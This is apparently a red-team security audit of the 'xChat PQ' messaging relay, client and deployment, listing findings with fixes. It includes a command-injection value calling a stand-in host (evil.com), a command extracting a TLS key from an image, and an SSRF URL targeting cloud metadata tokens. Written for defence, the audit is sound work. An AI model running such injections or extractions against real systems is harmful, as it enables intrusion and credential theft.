# xChat PQ — Security Audit Report
**Date:** 2026-03-16
**Scope:** Full codebase — server, client, crypto layer, infra/deployment
**Method:** Four independent red-team agents covering server.js, xchat.js+index.html, crypto primitives, and infrastructure/deployment
**Previous audits:** 2026-03-07, 2026-03-08, 2026-03-11, 2026-03-14 (all resolved)

---

## Executive Summary

| Severity | Count |
|---|---|
| CRITICAL | 5 |
| HIGH | 17 |
| MEDIUM | 20 |
| LOW | 16 |
| INFO | 12 |

**E2E encryption status:** Partially compromised — two independent paths allow unauthenticated messages to reach the UI. The most severe finding (CRIT-2) allows a malicious relay to deliver unsigned/forged messages that bypass Ed25519 verification entirely. Fix this before any production use.

**Privacy status:** The relay itself stores no wallets. The client leaks the raw wallet signature into `window.state` (CRIT-1), collapsing all key security to XSS resistance. Call signaling exposes real IP via STUN to any unauthenticated caller.

---

## CRITICAL — Fix Immediately

---

### CRIT-1 · Raw Wallet Signature in `window.state` / sessionStorage
**Files:** `xchat.js:5127`, `xchat.js:5490`, `xchat.js:5289–5295`
**Category:** Key Material Exposure

`state.authSig = base58Encode(signature)` stores the raw wallet signature on the state object, which is then exposed globally as `window.state = state` and `window.chatState = state`. The wallet signature is the root secret from which ALL keys are derived (ML-KEM keypair, Ed25519 signing key, contactId, storageKey, convKey). Any XSS on the page can call `window.state.authSig` → `deriveIdentity()` → full identity compromise including ability to decrypt all archived messages and forge messages as the victim.

Additionally, `tryAutoReconnect()` reads `sessionStorage.getItem('x1msg-sig-${wallet}')` and re-derives identity from it. The comment on line 5108 says "Never store the raw wallet signature" — the auto-reconnect path violates this.

**Fix:**
```js
// Remove entirely:
state.authSig = base58Encode(signature);  // line 5127 — DELETE

// Remove from tryAutoReconnect — use saveIdentityToSession/loadIdentityFromSession only
// sessionStorage raw-sig path in lines 5289–5295 — DELETE, rely on session identity

// Remove global exposure — pass specific values to xchat-calls.js via narrow interface:
window.state = state;     // line 5490 — REMOVE or replace with specific fields only
window.chatState = state; // line 5490 — REMOVE
```

---

### CRIT-2 · Ed25519 Verification Bypassed on Missing Contact Key
**Files:** `xchat.js:906–924`
**Category:** E2E Bypass / Message Forgery

The signature check at line 917 is `if (senderPubKey) { verify... }`. If `getOrCreateContact()` returns null (relay returned no keys, network error, or relay deliberately returns 404 for the sender), `senderPubKey` is undefined and the verification block is skipped entirely — the message is accepted and displayed with no authentication.

A malicious relay can exploit this: deliver a message from contactId X, simultaneously return 404 on `GET /api/identity/contact/X`, and the forged message passes through. This includes crafted `__PAYMENT_CONFIRM__` payloads with malicious `stealthEphPub`, fake messages impersonating contacts, and UI injection.

**Fix:**
```js
// Change from fail-open to fail-closed:
if (!senderPubKey) {
    console.warn('[Process] No signPubKey for sender — dropping', msg.id);
    return null;  // DROP — never accept without verification
}
const valid = verifyContent(senderPubKey, payload.sig, content, payload.timestamp, recipientContactId);
if (!valid) return null;
```

---

### CRIT-3 · TLS Private Key Baked Into Docker Image Layer
**Files:** `Dockerfile:25–32`
**Category:** Secrets Exposure

The private key is generated inside a `RUN` layer at image build time and committed to the image. Any operator who pushes the image to a registry (as documented in docker-compose.yml: `# image: ghcr.io/commoneffort/xchat3:latest`) exposes the TLS private key to anyone who can pull the image:
```
docker create <image> && docker cp <container>:/app/certs/key.pem .
```
Every relay running this image shares the same compromised TLS key.

**Fix:** Move cert generation to an `ENTRYPOINT` script:
```dockerfile
# Remove from Dockerfile RUN block — generate at container start instead
COPY entrypoint.sh /app/
ENTRYPOINT ["/app/entrypoint.sh"]
```
```bash
# entrypoint.sh
if [ ! -f /app/certs/key.pem ]; then
    openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:P-256 \
        -keyout /app/certs/key.pem -out /app/certs/cert.pem \
        -days 90 -nodes -subj "/CN=xchat-relay"
    chmod 600 /app/certs/key.pem
fi
exec node webapp/server.js relay
```

---

### CRIT-4 · One-Command Installer: Pipe-to-Bash Without Verification
**Files:** `install.sh:2–3` (usage comment), `install.sh:45`
**Category:** Supply Chain / RCE

The documented install method `curl -s https://...install.sh | bash` (with `-s` suppressing output) runs the script with no checksum or signature verification. GitHub account compromise, BGP hijack on Fastly CDN, or MITM yields root-level RCE on every deployer.

Same issue at line 45: `curl -fsSL https://deb.nodesource.com/setup_20.x | bash -` — nested pipe-to-bash for Node.js setup, no verification.

**Fix:**
```bash
# Document safe install form:
# curl -fsSL https://.../install.sh -o install.sh
# sha256sum install.sh  # verify against published checksum
# bash install.sh

# For nodesource (line 45), use the GPG-verified method or nvm:
curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.39.7/install.sh | bash
nvm install 20
# Or pin via apt with GPG key verification per nodesource docs
```

---

### CRIT-5 · HTTP Port 4000 Opened to Internet via ufw
**Files:** `install.sh:190–192`, `docker-compose.yml:10–11`
**Category:** Network Exposure / TLS Bypass

The installer opens port 4000/tcp to the entire internet via `ufw allow "$PORT/tcp"`. Port 4000 is unencrypted HTTP. All relay API endpoints, WebSocket auth, and identity registration are accessible without TLS from any IP, bypassing all HTTPS hardening.

In docker-compose.yml, `"4000:4000"` binds to `0.0.0.0`. Note: Docker bypasses ufw via iptables manipulation — even if ufw is configured correctly, Docker will open the port.

**Fix:**
```bash
# install.sh — remove the HTTP port line entirely:
# ufw allow "$PORT/tcp"   # DELETE THIS LINE

# docker-compose.yml — bind to localhost only:
ports:
  - "9443:9443"
  - "127.0.0.1:4000:4000"  # internal only
```

---

## HIGH Severity

---

### HIGH-1 · Command Injection via TLS_CERT/TLS_KEY Env Vars
**File:** `server.js:400–404`
**Category:** RCE at Startup

`ensureSelfSignedCert` uses string interpolation of env vars in `execSync`:
```js
`openssl req ... -keyout "${keyPath}" -out "${certPath}" ...`
```
If `TLS_KEY=/tmp/key.pem"; curl http://evil.com/$(id) #` the injected command executes as the server user at startup.

**Fix:** Validate paths before use and use `execFileSync` with argument array:
```js
if (!/^[a-zA-Z0-9/_.\-]+$/.test(certPath) || !/^[a-zA-Z0-9/_.\-]+$/.test(keyPath))
    throw new Error('Invalid cert path');
execFileSync('openssl', ['req', '-x509', '-newkey', 'rsa:2048',
    '-keyout', keyPath, '-out', certPath,
    '-days', '90', '-nodes', '-subj', '/CN=xchat-relay'], { stdio: 'pipe' });
```

---

### HIGH-2 · WS Auth Race: pendingChallenges Timer Deletes Wrong Entry
**File:** `server.js:2957–2964`
**Category:** DoS / Auth Timing

`pendingChallenges` is keyed by contactId. When a second connection arrives before the first authenticates, the map entry is overwritten. The first connection's 10s timeout fires and calls `pendingChallenges.delete(contactId)` — deleting the second connection's entry, not its own. An attacker who knows a target contactId can connect to the relay 9.9s into the victim's auth window, causing the timeout to delete the victim's pending entry and permanently block them from authenticating (repeatable in a loop).

**Fix:** Key `pendingChallenges` by a per-connection symbol, not by contactId:
```js
const connKey = Symbol();
const timer = setTimeout(() => {
    if (pendingChallenges.get(connKey)) {
        pendingChallenges.delete(connKey);
        if (ws.readyState === 1) ws.close(1008, 'Auth timeout');
    }
}, 10000);
pendingChallenges.set(connKey, { ws, nonce, timer, contactId });
```

---

### HIGH-3 · `window.state` Exposes Full PQ Identity (signPrivKey + mlKemSecretKey)
**File:** `xchat.js:5487–5490`
**Category:** Key Exposure

`window.state = state` and `window.chatState = state` expose the entire identity including `state.pqIdentity.signPrivKey`, `state.pqIdentity.mlKemSecretKey`, and `window.lsSet`/`window.lsGet` (which operate on encrypted localStorage). Any XSS or browser extension can drain all keys with a single line.

**Fix:** Remove global state exposure. xchat-calls.js and xchat-archive.js should use specific exported functions, not the full state object. Replace with a narrow interface:
```js
// Instead of window.state = state, expose only what cross-module code needs:
window._xchatSignRaw = (bytes) => signRaw(state.pqIdentity?.signPrivKey, bytes);
window._xchatGetContactId = () => state.pqIdentity?.contactIdB58;
// Remove: window.state, window.chatState
```

---

### HIGH-4 · TOFU Federation Allows Arbitrary Message Injection from Any Relay
**File:** `server.js:~1648–1653`
**Category:** Federation Security / Message Injection

Peer relay pubkeys are fetched via TOFU from `/api/relay/info` with no on-chain verification. Any operator who deploys a relay can register any pubkey and inject signed `/api/relay/inbound` messages targeting any local contactId — filling queues with spam, injecting malformed messages, or performing DoS.

**Fix (short-term):** Restrict federation to an explicit `TRUSTED_RELAY_DOMAINS` list configurable via env var. Reject inbound federation from unlisted peers. Long-term: verify relay pubkeys against on-chain PDA records.

---

### HIGH-5 · Unauthenticated Open Proxy via `/api/proxy` and `/api/og`
**File:** `server.js:2788, 2820`
**Category:** SSRF / Open Proxy

Both endpoints accept arbitrary URLs from unauthenticated internet callers (rate-limited at 60/min/IP — trivially circumvented with multiple IPs). The relay becomes an SSRF proxy for scanning external hosts, masking attacker IPs, and potentially reaching cloud metadata via DNS rebinding.

**Fix:** Restrict both endpoints to same-origin requests only:
```js
app.get('/api/proxy', (req, res) => {
    const origin = req.headers.origin || req.headers.referer || '';
    if (!ALLOWED_ORIGINS.has(origin.replace(/\/$/, '')))
        return res.status(403).json({ error: 'Not allowed' });
    // ... existing logic
});
```

---

### HIGH-6 · Call Signaling Unauthenticated — Caller Identity Spoofable
**Files:** `server.js:2707–2720`, `xchat-calls.js:199`
**Category:** Missing Authentication / IP Leakage

`POST /api/signal` accepts `{ from, to, signal }` with no authentication. The `from` field is relayed verbatim. Any attacker knowing a victim's contactId can spoof an incoming call from any identity, display in victim's UI as that identity, and extract their real IP via STUN ICE candidates (since ICE gathering begins on answer).

**Fix:** Require Ed25519 signature over `"call-signal:{callId}:{to}:{timestamp}"` in the signal body, verified against the registered `signPubKey` for the `from` contactId before delivery.

---

### HIGH-7 · `getOrCreateContact` Accepts Relay-Served Keys Without On-Chain Verification
**File:** `xchat.js:802–833`
**Category:** Key Substitution / E2E Bypass

Contacts added via incoming messages call `lookupContactKey()` which trusts relay-returned keys with no `keyHash` check against the on-chain PDA. A compromised relay can substitute keys for any first-contact sender. Subsequent messages to that contact are encrypted to the attacker's key.

**Fix:** After fetching keys from relay, verify `keyHash = SHA-256(mlKemPub || signPub)` against the on-chain PDA before accepting them. Existing contacts in `loadPersistedContacts` already do this — apply the same check to `getOrCreateContact`.

---

### HIGH-8 · x1-bootstrap Resolver Loads Crypto Libraries from CDN Without SRI
**File:** `x1-bootstrap/resolver.js:15–16`
**Category:** Supply Chain / Crypto Bypass

`@noble/hashes/sha256` and `@solana/web3.js` are imported at runtime from `esm.run` CDN with no integrity hashes. These are the exact libraries used to verify manifest signatures and per-file SHA-256 hashes. A compromised CDN or npm package makes `verifyManifest()` and `verifyFileHash()` always return true — serving arbitrary malicious content as "VERIFIED."

**Fix:** Bundle both libraries locally into the bootstrap package. No runtime CDN imports for security-critical code. Alternatively, use importmap integrity attributes (Chrome 127+):
```json
{ "integrity": { "https://esm.run/@noble/hashes/sha256": "sha256-<hash>" } }
```

---

### HIGH-9 · RSA-2048 Self-Signed Certs with 10-Year Validity
**Files:** `install.sh:114–116`, `Dockerfile:27–30`
**Category:** Cryptographic / Key Lifetime

RSA-2048 will be deprecated by NIST before 2036. A 10-year cert baked into a Docker image with the same private key for all containers is a prolonged blast radius. `-nodes` means no passphrase protection at rest.

**Fix:** Use ECDSA P-256, 90-day validity, regenerated at container start (per CRIT-3 fix):
```bash
openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:P-256 \
    -keyout certs/key.pem -out certs/cert.pem \
    -days 90 -nodes -subj "/CN=xchat-relay"
```

---

### HIGH-10 · `xchat-payments.js` Targets Mainnet RPC While System Is Testnet
**File:** `xchat-payments.js:5`
**Category:** Protocol Mismatch / User Funds at Risk

```js
const X1_RPC = 'https://rpc.mainnet.x1.xyz';  // ALL OTHER FILES USE TESTNET
```

If the `sendXNT` function is still reachable from any UI code path, it will send real mainnet funds while the rest of the system operates on testnet. Confirm whether this code path is live; if so change to testnet RPC immediately.

---

### HIGH-11 · Upload Memory DoS: Body Fully Buffered Before Cap Check
**File:** `server.js:975, 978–981`
**Category:** DoS / Memory Exhaustion

`express.raw({ limit: '50mb' })` fully buffers 50MB into heap before the 500MB total cap is checked. 10 concurrent requests from one IP = 500MB heap committed before any rejection. The 20 req/min rate limit is per-IP, easily circumvented with multiple IPs.

**Fix:** Read `Content-Length` header before accepting body:
```js
app.post('/api/upload', (req, res, next) => {
    const size = parseInt(req.headers['content-length'] || '0');
    if (size > 10 * 1024 * 1024) return res.status(413).json({ error: 'Too large' });
    if (fileStore.totalBytes + size > MAX_TOTAL_BYTES) return res.status(507).json({ error: 'Storage full' });
    next();
}, express.raw({ type: '*/*', limit: '10mb' }), ...);
```

---

### HIGH-12 · `data/identities.json` World-Readable
**File:** `data/identities.json`
**Category:** Information Disclosure / File Permissions

Current permissions: `rw-rw-r--` (664). Any local user can read the complete identity map (all registered contactIds + their signing and KEM public keys) in a single file read — more than the API exposes (API requires knowing a contactId first).

**Fix:**
```bash
chmod 640 data/identities.json data/queue.json data/relay-peers.json data/relay-names.json
chown xchat:xchat data/
```

---

### HIGH-13 · `isPrivateUrl` Does Not Block Cloud Metadata Hostnames
**File:** `server.js:2773`
**Category:** SSRF / Cloud Metadata

`metadata.google.internal` and `metadata.google` are not in the blocklist. On GCP deployments, `/api/proxy?url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` would exfiltrate the relay's service account credentials.

**Fix:**
```js
// Add to isPrivateUrl blocklist:
if (/^metadata\.(google\.internal|google|internal)$/i.test(hostname)) return true;
if (/^169\.254\.169\.254$/.test(hostname)) return true; // already present, keep
// Also add 100.100.100.200 (Alibaba Cloud metadata)
```

---

## MEDIUM Severity

---

### MED-1 · XSS: `renderPinnedBanner` Injects `pin.id` into onclick Without Escaping
**File:** `xchat.js:2751`

`onclick="scrollToMessage('${pin.id}')"` — while `pin.id` is validated at message receipt, `state.pinnedMessages` is loaded from encrypted localStorage. A prior XSS writing to `lsSet` can inject a crafted id. Use `data-*` attributes:
```js
`<div data-msg-id="${escapeHtml(pin.id)}" onclick="scrollToMessage(this.dataset.msgId)">`
```

---

### MED-2 · XSS: `renderVaultFile` and `decryptFailed` Inject IDs Directly into onclick
**Files:** `xchat.js:4431, 4434, 2228`

`onclick="vaultDownload('${bm.id}')"` and `onclick="dismissBrokenMessage('${msg.id}', event)"` — safe only by accident of ID format. Replace with `data-*` pattern throughout.

---

### MED-3 · Message Replay: No Per-Message Nonce in Signed Payload
**File:** `xchat.js` / `xchat-pq-crypto.js:305–314`
**Category:** Replay Attack

Signatures bind to `(content, timestamp, recipientContactId)` but no nonce. A malicious relay can replay old encrypted blobs with new `id` values, bypassing `seenMessageIds` deduplication (which is keyed on relay-controlled outer `id`, not the authenticated payload).

**Fix:** Add a client-generated `nonce: crypto.getRandomValues(new Uint8Array(16))` to the signed payload, included in `buildSignDigest`. Recipient rejects if nonce was seen in current session.

---

### MED-4 · keyHash Verification Skipped When Field Is Absent
**File:** `xchat.js:1713–1719`

`if (saved.keyHash) { verify... }` — contacts persisted before the keyHash field was introduced (or by a relay stripping it) load with unverified keys. Change to reject contacts missing keyHash:
```js
if (!saved.keyHash) { console.warn('skipping legacy contact'); continue; }
```

---

### MED-5 · X1NS Resolution Returns Keys Without On-Chain keyHash Verification
**File:** `xchat.js:1017–1026`

`resolveX1nsNameToContactId()` keys come from the relay with no on-chain keyHash check. A compromised relay can return attacker-controlled keys for any X1NS name. Apply the same `computeKeyHash` verification used in `loadPersistedContacts`.

---

### MED-6 · Archive convKey Is Static — No Backward Secrecy
**File:** `xchat-pq-crypto.js:411–416`
**Category:** Cryptographic Design

`deriveConvKey(mySignPrivKey, theirSignPubKey)` is deterministic for the lifetime of both identities. A future compromise of either signing key decrypts ALL archived history. The per-message ML-KEM layer provides forward secrecy for live messages, but archived batches lose this property.

**Short-term fix:** Document clearly in the privacy model. **Long-term fix:** Include a per-epoch ratchet: `convKey = HKDF(baseSharedSecret, latestOnChainCid, 'xchat-conv-v1')`.

---

### MED-7 · Archive Batch Restore Doesn't Validate Owner/Sequence
**File:** `xchat-archive.js:254–260`

`tryRestoreFromIPFS` decrypts and accepts batches without checking `batch.contact === contactId`, `batch.seq` monotonicity, or `batch.from` attribution. After decryption, validate all fields before adding to message history.

---

### MED-8 · Receipt Signing Uses Non-Canonical JSON (Property Order Dependency)
**File:** `xchat-pq-crypto.js:375`

`signReceipt` signs `JSON.stringify(receiptObj)` without sorting keys. Signature verification fails if object property order differs across JS engines or JSON round-trips. Fix: sort keys before signing:
```js
const canonical = JSON.stringify(Object.fromEntries(Object.keys(receiptObj).sort().map(k => [k, receiptObj[k]])));
const digest = sha256(enc(canonical));
```

---

### MED-9 · Full Payment Conf (Including stealthEphPub) in DOM `data-conf` Attributes
**File:** `xchat.js:2026–2044`

The entire payment conf JSON (stealthEphPub, receipt ciphertext, txSignature) is base64-encoded into `data-conf` attributes on multiple DOM buttons. Any XSS, extension, or `document.querySelectorAll('[data-conf]')` dumps all payment details. Store conf in a Map keyed by a random button ID instead.

---

### MED-10 · CSP `connect-src wss:` Wildcard — Amplifies Any XSS
**File:** `server.js:616`

`connect-src 'self' wss: https://...` — `wss:` allows WebSocket connections to any server on the internet. Any XSS can exfiltrate to attacker's WS server. Restrict to relay origin:
```
connect-src 'self' wss://193.34.212.186:9443 https://rpc.testnet.x1.xyz ...
```

---

### MED-11 · `xchat-publish.js` Symlink Traversal Outside Site Directory
**File:** `tools/xchat-publish.js:84–98`

`collectFiles()` follows symlinks without checking that resolved paths remain inside `siteDir`. A symlink pointing to `/etc/ssl/certs` or `~/.ssh/id_ed25519` causes the sensitive file to be uploaded to public IPFS permanently.

**Fix:**
```js
const resolved = fs.realpathSync(fullPath);
if (!resolved.startsWith(path.resolve(siteDir) + path.sep)) continue; // skip escaping symlinks
```

---

### MED-12 · Systemd Unit Missing Critical Hardening Directives
**File:** `install.sh:161–186`

Missing: `PrivateTmp=yes`, `ProtectHome=yes`, `PrivateDevices=yes`, `RestrictAddressFamilies=AF_INET AF_INET6`, `CapabilityBoundingSet=`. Add all five to the `[Service]` block.

---

### MED-13 · Port 4000 Internal Announcement Flood (seenAnnounceIds Eviction)
**File:** `server.js:2041–2046`

An attacker can flood 10,000 unique fake CIDs to fill `seenAnnounceIds`, triggering eviction of 500 real entries, which allows replay of previously-seen announces. Lower the cap to 1,000 and use LRU eviction instead of sort-and-slice.

---

### MED-14 · `relay.env` Written Without File Permission Restriction
**File:** `install.sh:133–157`

No `chmod` after writing `relay.env` — world-readable by default. Fix:
```bash
cat > relay.env <<EOF
...
EOF
chmod 600 relay.env
chown "$SERVICE_USER:$SERVICE_USER" relay.env
```

---

### MED-15 · Docker-Compose: Writable Root Filesystem
**File:** `docker-compose.yml:39`

`read_only: false` allows a compromised relay to modify container files. Fix:
```yaml
read_only: true
tmpfs:
  - /tmp:size=100m
  - /app/certs:size=1m
```

---

### MED-16 · Docker: No Memory/CPU Resource Limits
**File:** `docker-compose.yml`

IPFS cache and WebSocket floods can exhaust host resources. Add:
```yaml
deploy:
  resources:
    limits:
      memory: 2g
      cpus: '2.0'
```

---

### MED-17 · `walletSig.length < 32` Check — Should Be `!== 64`
**File:** `xchat-pq-crypto.js:49`

Ed25519 signatures are exactly 64 bytes. A 32–63 byte value passes the check silently, producing a low-entropy identity. Fix: `if (walletSig.length !== 64) throw new Error('wallet signature must be 64 bytes')`.

---

### MED-18 · `xchat-calls.js` Call Timeout: Self-Comparison Is Always True
**File:** `xchat-calls.js:181`

`if (callState.status === 'outgoing' && callState.callId === callState.callId)` — the second condition is a tautology, always `true`. Fix:
```js
const originalCallId = callState.callId;
setTimeout(() => {
    if (callState.status === 'outgoing' && callState.callId === originalCallId) {
        endCall();
    }
}, 60000);
```

---

### MED-19 · `proxyFetch` Response Body Has No Size Cap
**File:** `server.js:2747–2749`

Entire response is buffered to memory with no limit. An attacker pointing `/api/proxy` at a large file exhausts RAM. Add a 5MB buffer cap:
```js
resp.on('data', c => {
    chunks.push(c);
    if (chunks.reduce((s, b) => s + b.length, 0) > 5 * 1024 * 1024) {
        resp.destroy(); reject(new Error('Response too large'));
    }
});
```

---

### MED-20 · Extension Renderer CSP Allows All HTTPS Origins
**File:** `x1-extension/renderer/render.html:16`

`connect-src https: wss:` is a wildcard. Restrict to specific known hosts:
```
connect-src https://rpc.testnet.x1.xyz https://vault.x1.xyz
```

---

## LOW Severity

---

### LOW-1 · `b64encode` Via Spread Operator Fails on Arrays > ~65k Bytes
**File:** `xchat-pq-crypto.js:576–578`
```js
// Current (throws RangeError on large arrays):
btoa(String.fromCharCode(...bytes))
// Fix:
let s = ''; for (let i = 0; i < bytes.length; i++) s += String.fromCharCode(bytes[i]); return btoa(s);
```

---

### LOW-2 · Encrypt-Then-Sign Inverted: Receipt Signed Over Plaintext, Not Ciphertext
**File:** `xchat.js:1767–1774`

Signature is `Ed25519(SHA-256(receiptJSON))` while ciphertext is separate. Standard is Sign-Then-Encrypt or Encrypt-Then-Sign(ciphertext). Current approach means the signature doesn't commit to the IV or ciphertext bytes. Low risk given the AES-GCM tag already authenticates, but should be documented.

---

### LOW-3 · tryAutoReconnect Reads Raw Signature from sessionStorage if Written by Old Version
**File:** `xchat.js:5289–5295`

Users who connected with an older app version may have the raw signature in sessionStorage. The `sessionStorage.removeItem` at line 5113 only runs in the new version's `connectWallet` path. The auto-reconnect path still reads and uses it. Ensure removal before use:
```js
const rawSig = sessionStorage.getItem(cacheKey);
sessionStorage.removeItem(cacheKey); // always remove immediately
if (rawSig) { /* derive and continue */ }
```

---

### LOW-4 · `xchat-payments.js` Legacy `renderPaymentBubble` Injects Unsanitized txSignature in href
**File:** `xchat-payments.js:124, 138`

`<a href="https://explorer.x1.xyz/tx/${data.txSignature}">` — no validation that txSignature is valid base58. Use `safeUrl()` consistent with main xchat.js payment card rendering.

---

### LOW-5 · ECDH: No Explicit Low-Order Point Check After edwardsToMontgomery
**Files:** `xchat-pq-crypto.js:412–415`, `ipfs-upload.js:38–43`

A malicious contact could register an Ed25519 key that maps to a low-order X25519 point, making ECDH output predictable. `@noble/curves` x25519 rejects all-zero output, partially mitigating this. Add explicit validation of the converted key against the 8 known low-order X25519 points.

---

### LOW-6 · DNS Rebinding Not Mitigated in proxyFetch
**File:** `server.js` (all `isPrivateUrl` call sites)

`isPrivateUrl` is syntactic (evaluated before connection). DNS rebinding can resolve a public hostname to 127.0.0.1 at connection time. Full fix requires resolving DNS before connection and re-checking the IP, or restricting proxyFetch to an allowlist of known-good domains.

---

### LOW-7 · `/api/signal` Has No Per-Call Rate Limit
**File:** `server.js:2707`

The call signal endpoint has only the global API rate limit. An attacker can flood a target contactId with spoofed call signals at the rate limit without additional throttling. Add per-target-contactId rate limiting.

---

### LOW-8 · Queue Depth / Connected Clients Exposed Unauthenticated in relay/info
**File:** `server.js:2444–2445`

`queueDepth` and `connectedClients` enable traffic analysis: observe before/after sending a message → confirm whether target is online. Remove or redact these from the public response.

---

### LOW-9 · seenMessageIds Key Names Leak Wallet Addresses (Unencrypted LocalStorage Keys)
**File:** `xchat.js:1569`

`xchat-seen-ids-${state.wallet}` — the key name is unencrypted. An attacker with localStorage read access (not the decryption key) can enumerate all wallets that have used xChat on that browser.

---

### LOW-10 · relay.env and queue.json World-Readable
**Files:** `data/queue.json` (664), data directory

Apply `chmod 640` to all files in `data/` except `relay-identity.json` which is already 600.

---

### LOW-11 · `API_BASE` Writable from localStorage — Persistent Relay Redirect
**File:** `xchat.js:141–149`

`localStorage.getItem('xchat-relay-url')` can redirect all API calls to an attacker relay. Any XSS writing to this key creates a persistent backdoor. Restrict `API_BASE` override to a validated allowlist.

---

### LOW-12 · `xchat-publish.js` Accepts HTTP IPFS Gateway URLs
**File:** `xchat-publish.js:74`

`--ipfs-gateway http://...` is accepted, uploading files over unencrypted HTTP. Add validation: `if (!gateway.startsWith('https://')) throw new Error('IPFS gateway must use HTTPS')`.

---

### LOW-13 · Docker Base Image Not Pinned by Digest
**File:** `Dockerfile:7`

`FROM node:20-alpine` is a mutable tag. Pin by digest:
```dockerfile
FROM node:20-alpine@sha256:<current-digest>
```

---

### LOW-14 · Log Injection via X-File-Name Header
**File:** `server.js:984, 988`

Filename decoded from `X-File-Name` header is logged without stripping ANSI escape sequences. A crafted filename like `\x1b[2J` can clear the terminal log or inject fake log entries.

---

### LOW-15 · `/api/relay/info` Timestamp Allows Year-5138 Future Values
**File:** `server.js:2609–2614`

Federation inbound timestamp validated as `> 0` but not `< nowSecs + 3600`. Add upper bound to reject obviously-future timestamps from misconfigured clocks.

---

### LOW-16 · ICE STUN Reveals Real IP to Call Peer
**File:** `xchat-calls.js:9–12`

With no TURN server, ICE candidates expose the user's real IP to the call peer. Combined with HIGH-6 (unauthenticated call invitations), any attacker can trigger ICE gathering and learn the victim's real IP by sending a spoofed call signal.

**Partial fix:** Add a TURN server option. Document the IP disclosure in the call UI.

---

## INFO

---

### INFO-1 · Ed25519 WS Auth Nonce Has No Domain Separator
`signRaw(signPrivKey, nonce)` — nonce has no prefix. Add `"xchat-ws-auth:v1:"` before signing as defense-in-depth against cross-protocol confusion.

### INFO-2 · HKDF Uses Empty Salt Throughout
Multiple HKDF calls use `new Uint8Array(0)` salt. RFC 5869 defines this as valid (uses HMAC zeros as PRK), but a fixed application salt provides defense-in-depth for low-entropy IKM edge cases (hardware wallets).

### INFO-3 · No ML-KEM Key Confirmation Step
Post-KEM, neither party exchanges confirmation of the shared secret before use. A decapsulation mismatch manifests as AES-GCM auth failure (fail-secure), but explicit key confirmation is a standard NIST recommendation for KEM-based KEX.

### INFO-4 · `signContent` Parameter Named `recipientStealthId` But Passed `contactId`
**File:** `xchat-pq-crypto.js:280` — naming hazard. Rename to `recipientContactId` to prevent future regression.

### INFO-5 · `xchat-pq-crypto.js` `deriveFileKey` and `ipfs-upload.js` computeSharedSecret Are Parallel Implementations
Two different file key derivation paths with different HKDF info strings (`xchat-pq-v1-file` vs `x1-msg-v1-x1-file-v1`). Consolidate into `xchat-pq-crypto.js` and document which path is used for which file type.

### INFO-6 · @solana/web3.js and @noble/* Loaded Without SRI in index.html importmap
**File:** `index.html:14–24` — No integrity hashes on importmap entries. Add `integrity` fields when supported by target browsers.

### INFO-7 · `payload.from` Falls Back to Wallet Address If pqIdentity Is Null
**File:** `xchat.js:730` — `from: state.pqIdentity?.contactIdB58 || from` where `from` is `state.wallet`. If identity is null at send time, wallet address is sent to relay. Make this a hard-fail instead of silent fallback.

### INFO-8 · ipify.org Called at Relay Startup (Privacy Disclosure)
**File:** `server.js:417` and `install.sh:124` — Relay's IP is disclosed to ipify.org on every startup. Operators should set `RELAY_DOMAIN` explicitly in production.

### INFO-9 · CID Validation Regex Too Broad
**File:** `server.js:1896` — `[a-zA-Z0-9]{46,62}` accepts strings that aren't valid IPFS CIDs. Tighten to: CIDv0: `/^Qm[1-9A-HJ-NP-Za-km-z]{44}$/`, CIDv1: `/^bafy[a-z2-7]{55}$/`.

### INFO-10 · Part of wallet address logged in xchat-calls.js
**File:** `xchat-calls.js:315` — `fromAddress.slice(0,8)` logged to console. Strip this for privacy-sensitive deployments.

### INFO-11 · Health Checks Use `--no-check-certificate`
**Files:** `Dockerfile:43`, `docker-compose.yml:31` — Necessary while using self-signed cert, but documents itself as a long-term debt. Resolved when real cert is mounted.

### INFO-12 · `openssl` Left in Final Docker Image
**File:** `Dockerfile:10` — openssl installed via apk remains in running container. Switch to multi-stage build per CRIT-3 fix to remove it from the runtime image.

---

## Priority Remediation Order

### Immediate (before any production traffic)
1. **CRIT-2** — Ed25519 bypass: one-line fix, critical E2E impact
2. **CRIT-1** — Remove `state.authSig` and `window.state` exposure
3. **CRIT-5** — Remove port 4000 from ufw and docker-compose public binding
4. **HIGH-6** — Call signaling auth
5. **HIGH-1** — Command injection in ensureSelfSignedCert

### Before any public deployment
6. **CRIT-3** — Move TLS key gen to entrypoint
7. **HIGH-2** — WS auth race DoS
8. **HIGH-3** — Remove `window.state` global
9. **HIGH-10** — xchat-payments.js mainnet RPC
10. **HIGH-5** — Restrict /api/proxy and /api/og to same-origin

### Before federation goes live
11. **HIGH-4** — TOFU federation: add TRUSTED_RELAY_DOMAINS allowlist
12. **HIGH-7** — getOrCreateContact on-chain keyHash verification
13. **MED-1, MED-2, MED-3, MED-10** — Message replay nonce, keyHash gaps, CSP hardening

### Infrastructure hardening (ongoing)
14. All remaining MEDIUM items
15. File permissions (HIGH-12, LOW-10)
16. Docker hardening (MED-3, MED-4, MED-15, MED-16, LOW-13)
